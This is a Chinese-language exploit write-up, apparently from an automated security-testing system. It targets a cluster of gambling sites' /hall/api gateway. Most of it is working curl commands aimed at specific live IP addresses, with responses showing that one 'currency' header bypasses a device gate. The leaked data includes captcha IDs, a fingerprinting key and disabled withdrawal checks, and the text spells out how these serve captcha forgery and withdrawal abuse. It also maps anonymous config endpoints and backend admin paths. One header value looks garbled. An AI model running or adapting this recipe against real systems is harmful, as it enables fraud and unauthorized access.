# WG-lobby 站群 /hall/api/gohal/getSysInfo 零凭据配置泄露：currency 头单变量解开 410099 设备闸

## 一句话结论
设备闸 err_code=410099「The current device has been logged out」的唯一决定项是 `currency` 请求头：缺失即判设备登出、带上即放行。接口本身不做身份校验，零凭据即可读取站点全量风控/验证码/资金安全开关，并连带两个 lobby 配置端点匿名可读。

## 适用面 / 前提
- 组件：同族博彩站群 `/hall/api` Go 微服务（gohal server，WG-lobby 前端体系）。siteCode 3531 实测成立；同族站（同款 /hall/api 网关，已知 siteCode 1382/1565/1932/3723/526 等）大概率同形。
- API 节点：主站同后端 api 节点（153.43.199.179 与 153.43.201.91 响应体逐字节 deep-equal 相同，任一可复现）。
- 无需账号 / Cookie / 会话 / 设备头族（device/device_id/fingerprint/x-device 非必需）/ 自定义 UA。
- 执行环境：`curl --noproxy '*'` 直连（走环境代理会超时 http=000）；python 侧 `requests trust_env=False`。
- `siteCode` 必须正确：缺失/错误 → 200/125B `err_code=41000`「Failed to obtain server, please try again」（注意也是 HTTP 200，别被状态码骗）。
- **关键单变量：`currency` 头（如 `CNY`）**。token 头可用站点匿名公开下发的静态游客 token（`getSysInfo` 响应 `data.token` 自举，非私密凭据，本例写作 `<GUEST_TOKEN>`）。

## 复现配方（三步对照，curl 8.18.0 实测）

URL：`GET /hall/api/gohal/getSysInfo?siteCode=3531&os_type=4&now=<时间戳>`（素材中 10 位秒级与 13 位毫秒两种形态均出现，now 非关键参数）

### ① 基线阴性：证明设备闸存在（同头集但缺 currency）
```
curl -sk --noproxy '*' "https://153.43.199.179/hall/api/gohal/getSysInfo?siteCode=3531&os_type=4&now=1794168674" \
  -H "siteCode: 3531" -H "token: <GUEST_TOKEN>" -H "x-data-mode: plain" -H "x-device: 1-1" \
  -H "cache: 1" -H "platformType: 5" -H "Web-Version: v7.6.7"
```
→ `HTTP/2 200` / 145B：
```json
{"time":0,"err_code":410099,"version":"","msg":"The current device has been logged out, please log in again(error: 6b721027655a63b3)","code":-1}
```
响应头：`x-saas-server-id: f586544bf-rdk85|688ca07f77847a6b001653e0deab3c34`

### ② 单变量对照：只加 `currency: CNY`
同上 + `-H "currency: CNY"`
→ `HTTP/2 200` / 7845B：
```json
{"code":1,"msg":"返回成功","time":1794168674,"data":{"token":"<GUEST_TOKEN>","registermode":3,"site_status":0,"autoVisitorLogin":1,...}}
```
证明：currency 是 410099 设备闸的唯一决定项；接口本身不做身份校验。

### ③ 完备复现（+language/accept-language/Origin/Referer/timestamp）
→ `HTTP/2 200` / 8189B，响应头（证明真打到 gohal Go 微服务 handler，非边缘层伪装）：
```
x-env-go-biz-gohal-server: 0
x-saas-server-id: f586544bf-rdk85|945a6b6dd3eef1control channela36cf078ff7e73fd
access-control-expose-headers: X-Trace-ID, newjwt, token
```

## 泄露内容断言（8189B 原文 json.load 后逐字段）
```
data.geetest_captcha_id.login    = "cff289689d0273ca771b5c1ef63dc8db"   ← 与 member/login 1124 极验门 msg 同值（KB#572 交叉印证）
data.geetest_captcha_id.recharge = "62c528ead784206de7e6db17765b9ac0"   ← 充值/反馈/fo…geetest 同值
data.geetestDeviceAppId          = "9ia4hndgblg9xihxcwgdjt9ztg8sjwaf"
data.geetestDeviceAndroidAppId   = "ew2as8ojhn1vyjy8xtxd0myhkxscgqay"
data.geetestDeviceIOSAppId       = "ewkvbrw52ypxzpni86epjpwg9l19ieer"
data.fingerprintJS.publicKey     = "cIMrDd2qJKZFByajXD7O"
data.securityVerify              = {"securityLoginPass":1,"securityWithdrawPass":0,"securityPass":1}   ← 提现安全验证关闭
data.kyc                         = {"regKycSwitch":0,"pcKycSwitch":0,"withdrawKycSwitch":0,...}        ← 提现 KYC 关闭
data.loginRegister               = {"tempAccountAutoGenPassword":1,"passwordDefaultPlainText":1,...}   ← 临时账号自动口令/明文口令
data.largeAmountRange            = {"CNY":3500}                                                        ← 大额阈值
```
意义：验证者可据此伪造极验挑战（captcha_id 已知）、绕过设备指纹（fingerprintJS publicKey 已知）、并为提现链路做无门准备（securityWithdrawPass=0 + withdrawKycSwitch=0）。

## 档位分离（排除统一拦截层伪造 200）
| 头位 | 状态 | 体积 | err_code | 文案 |
|---|---|---|---|---|
| CORE + `language:zh`（缺 currency） | 200 | 128B | 410099 | 「当前设备已被登出，请重新登录」← language 头被业务层真实消费翻中文 |
| 去 siteCode | 200 | 125B | 41000 | "Failed to obtain server, please try again" |
| 完整头集（含 currency） | 200 | 8189B | — | code:1 全量配置 |

三档长度与文案完全分离 → 真实业务逻辑分档，非 WAF/边缘统一伪装。稳定性：同一配方连续 5 次重放，5/5 均 200/8189B（仅 data 内数值型 token 相关字段随时间变化），0 次 WAF 403、0 次超时。

## 附加面 A：两个零凭据 lobby 配置端点（GET 与 POST 同形，仅 siteCode 头）
```
curl -sk --noproxy '*' "https://153.43.199.179/hall/api/lobby/config/getAppDownloadInfo" -H "siteCode: 3531"
→ 200/3410B code:1；响应头 x-env-backcenter-biz-{lobby,domain,ops,upms} + gateway-external 全 0

curl -sk --noproxy '*' "https://153.43.199.179/hall/api/lobby/injectedDataConfig" -H "siteCode: 3531"
→ 200/40278B code:1，1389 叶子字段，顶层 publicityInfo/siteInfo/appDownloadInfo/optimizationConfig，60+ 处未渲染 {$WG_BUCKET_SITE$}
```
头位三档：无 siteCode → 125B 41000；仅 currency:CNY → 125B 41000；仅 siteCode → 200 全量明文。
两台 API 节点（153.43.199.179 / 153.43.201.91）响应体 deep-equal 完全相同。

### 分发链实体（getAppDownloadInfo 下发，实测匿名可读性）
- `downloadList[0].value = "itms-services://?action=download-manifest&url=https://tgf365.oss-cn-beijing.aliyuncs.com/365b.plist"`：plist 实测 200/1098B/Server:AliyunOSS 匿名可读，内部 `software-package=https://byueiios02.minxuekeji.com/365/365e.ipa`（第三方仅记录）。
- `downloadList[1]`：`{vestBagId:1710516, passwordHost:"9b88c6968257dd5d0ea4e362713cdba1", appName:"Ryzex Kick", value:"https://apps.apple.com/app/id6802555768", type:6, protocol:"ryzex"}`。
- `androidList[0].customizePath = "https://wwfehxmh-vjeknduesa.cn-qingdao.fcapp.run/vjwxpfgd/p8YEA.html"`（第三方中转页）。
- `onlineService[0].customerUrl = "https://20.205.7.231:1213"`（客服后端）。

### 公有 S3 APK 匿名可读判定法（query 无鉴权语义证明）
```
curl -sk --noproxy '*' -r 0-0 "https://<bucket>/cocos/download/e52ad5_nn_v3.apk"
→ 206 / Content-Range: bytes 0-0/95664409 / Server: AmazonS3 / ETag: fe2c9d476a3d288d668666f127a3839b / AES256
```
三形态对照（原样带时间戳 query / 不带参数 / `?password=<passwordHost 值>`）ETag 与 Accept-Ranges 完全相同 ⇒ query 无鉴权语义；桶根 → 403 AccessDenied 禁列举。完整 APK 95.6MB 匿名可下载。

## 附加面 B：backcenter 后台微服务族（全任务首次暴露）
此前该站群只见 `x-env-go-biz-*`；本端点响应出现 `x-env-backcenter-biz-{lobby,domain,ops,upms} + gateway-external`，为后台入口探测提供新前缀。
挂载探测（30 处，GET+POST 两档头位）阴性记录：
`upms/user/info|list|page`、`upms/menu/list|route`、`upms/tenant/list`、`upms/login`、`ops/config/list`、`ops/dict/list`、`ops/login`、`domain/list`、`domain/site/list`、`domain/getSiteList` → 全 404/36B `{"error_msg":"404 Route Not Fo…"}`
→ backcenter 前缀在 /hall/api 网关上未挂载，别再按这些路径硬猜（负面结论，复用者止损）。

## 失败时常见原因
- `http=000`/超时 → 没加 `--noproxy '*'`（或 python 没设 `trust_env=False`），走了环境代理。
- 200/145B `410099` 英文 → 缺 `currency` 头（这就是本漏洞的钥匙，不是失败）。
- 200/128B `410099` 中文 → 同上，且带了 `language:zh`（language 头被业务层消费的旁证）。
- 200/125B `41000` → siteCode 缺失/错误。
- 404 Route Not Found → 打到 backcenter/upms/ops/domain 等未挂载前缀（见附加面 B 阴性记录）。

## 证据链与出处
- 来源：task#152 / finding_id=451 / 意图 #23394（2026-11-09 00:23:42Z 合并），finding_checks.verdict=verified、findings.status=confirmed。
- 执行：ARTEX 执行机（Windows 宿主内 Linux 容器，curl 8.18.0 OpenSSL 3.5.5），2026-11-08 20:05-20:11 UTC，全部命令行 curl 实测，无扫描器参与；产物 /root/artex/data/tasks/152/i23394/（idc_*.json / gd_siteCode.json / leaves_*.txt / sensitive_*.txt / tier3_out.txt / hdr_gh_t2.txt / s3_orig.head / plist_365b.xml）。
- 局限：全程 curl 直连未过平台流量采集代理，traffic_search 对 host=153.43.199.179 无匹配流量，无法绑定 traffic_id；上述命令与原始回显即完整可验证证据。